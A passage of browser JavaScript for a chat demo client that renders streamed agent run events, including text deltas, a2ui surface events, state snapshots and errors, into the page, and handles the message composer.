
          if (event && typeof event === "object") {
            if (event.type === "RUN_FINISHED" || event.type === "RUN_ERROR") ended = true;

            consume(event, body, blocks, labels, stamp, live);
          }
        }
      }
    }
  }
}

function interrupted(body, stamp, reason) {
  dropCaret();

  for (const node of [...body.querySelectorAll(".a2ui-waiting")]) node.remove();

  const cut = document.createElement("p");

  cut.className = "a2ui-refused";
  cut.textContent = "Interrupted: the run ended before it finished, so this answer is incomplete.";
  cut.title = reason;
  body.appendChild(cut);
  note("INTERRUPTED", reason, stamp());
}

function consume(event, body, blocks, labels, stamp, live) {
  const type = String(event.type || "");

  note(type, prettyType(type), stamp());

  if (type === "TEXT_MESSAGE_START") {
    const meta = event.metadata || {};

    labels.set(event.messageId, meta.field || "");
  } else if (type === "TEXT_MESSAGE_END") {
    const block = blocks.get(event.messageId);

    // the whole field has arrived, so the markers are now matchable
    if (block) block.textContent = plain(block.textContent);
  } else if (type === "TEXT_MESSAGE_CONTENT") {
    let block = blocks.get(event.messageId);

    if (!block) {
      const field = labels.get(event.messageId);

      if (field) {
        const tag = document.createElement("p");

        tag.className = "field-label";
        tag.textContent = field;
        body.appendChild(tag);
      }

      block = document.createElement("p");
      blocks.set(event.messageId, block);
      body.appendChild(block);
    }

    dropCaret();
    block.append(document.createTextNode(String(event.delta || "")));
    block.appendChild(caret());
    el("messages").scrollTop = el("messages").scrollHeight;
  } else if (type === "CUSTOM" && event.name === "a2ui.surface.open") {
    dropCaret();
    openSurface(body, event.value || {}, live);
  } else if (type === "CUSTOM" && event.name === "a2ui.surface.block") {
    appendBlock(event.value || {}, live);
  } else if (type === "CUSTOM" && event.name === "a2ui.surface.close") {
    closeSurface(event.value || {}, live);
  } else if (type === "CUSTOM" && event.name === "a2ui.surface") {
    dropCaret();

    // the streamed text was the live preview of these same fields; keeping both would
    // say everything twice, so the surface replaces it once it lands
    for (const node of [...body.children]) node.remove();

    renderSurface(body, event.value);
    el("messages").scrollTop = el("messages").scrollHeight;
  } else if (type === "STATE_SNAPSHOT") {
    // record what the assistant said, from the snapshot rather than from the DOM, so
    // the value sent back is exactly the one the server reads into dspy.History
    const field = current.demo.reply;
    const said = field ? event.snapshot?.[field] : null;

    if (typeof said === "string" && said.trim()) {
      current.transcript.push({ role: "assistant", content: said.trim() });
    }
  } else if (type === "RUN_ERROR") {
    dropCaret();

    for (const node of [...body.querySelectorAll(".a2ui-waiting")]) node.remove();

    const fail = document.createElement("p");

    fail.className = "a2ui-refused";
    fail.textContent = String(event.message || "the run failed");
    body.appendChild(fail);
  }
}

function prettyType(type) {
  return type.toLowerCase().replaceAll("_", " ");
}

function caret() {
  const mark = document.createElement("i");

  mark.className = "caret";
  mark.setAttribute("aria-hidden", "true");

  return mark;
}

function dropCaret() {
  for (const mark of document.querySelectorAll(".caret")) mark.remove();
}

/* ---------------------------------------------------------------- the composer */

const input = el("input");

input.addEventListener("input", () => {
  input.style.height = "auto";
  input.style.height = `${Math.min(input.scrollHeight, 160)}px`;
});

input.addEventListener("keydown", (event) => {
  if (event.key === "Enter" && !event.shiftKey) {
    event.preventDefault();
    el("composer").requestSubmit();
  }
});

async function submit(text) {
  if (!text || busy) return;

  busy = true;
  input.value = "";
  input.style.height = "auto";
  el("send").disabled = true;
  el("send").textContent = "Running";

  try {
    await send(text);
  } catch (error) {
    note("RUN_ERROR", `${error.name}: ${error.message}`, "—");
  } finally {
    busy = false;
    el("send").disabled = false;
    el("send").textContent = "Send";
    dropCaret();
    input.focus();
  }
}

el("composer").addEventListener("submit", (event) => {
  event.preventDefault();
  submit(input.value.trim());
});

paintPages();
openThread(startThread(DEMOS[0]));
